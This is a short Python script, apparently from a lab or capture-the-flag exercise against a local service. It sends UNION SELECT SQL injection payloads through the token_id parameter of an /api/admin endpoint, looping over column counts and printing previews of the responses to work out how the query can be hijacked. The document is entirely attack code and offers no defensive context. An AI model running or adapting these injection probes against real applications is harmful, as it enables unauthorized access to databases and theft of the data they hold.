import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# The admin endpoint returns raw query result as plain text
# Try UNION SELECT with different column counts
for cols in range(1, 5):
    sel = ",".join("'" + str(i) + "'" for i in range(1, cols+1))
    t = f"1' UNION SELECT {sel}--"
    url = f"{base}/api/admin?token_id={quote(t)}"
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        print(f"[{cols} cols] len={len(body):4d} body_preview={body[:200]!r}")
    except Exception as e:
        print(f"[{cols} cols] ERROR: {e}")

